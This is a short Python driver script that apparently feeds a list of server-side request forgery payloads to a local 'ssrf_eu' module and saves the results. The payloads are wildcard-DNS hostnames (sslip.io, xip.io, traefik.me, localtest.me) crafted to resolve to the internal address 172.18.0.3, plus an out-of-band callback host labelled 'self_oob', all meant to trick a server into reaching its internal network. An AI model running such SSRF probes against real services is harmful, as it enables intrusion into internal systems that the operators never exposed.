import sys,json
sys.path.insert(0,'/root/i85414')
import ssrf_eu as S
t={
 "a_ssl3":"http://172.18.0.3.sslip.io/",
 "b_xip":"http://172.18.0.3.xip.io/",
 "c_traf":"http://172.18.0.3.traefik.me/",
 "d_localtest":"http://172.18.0.3.localtest.me/",
 "e_sslip_alt":"http://172-18-0-3.sslip.io/",
 "f_example":"http://example.com/",
 "g_self_oob":"https://clash.tg-cc755.cn:8450/",
}
out=S.run(t,2)
json.dump(out,open("/root/i85414/ssrf_s2b.json","w"),indent=1); print("DONE",len(out))
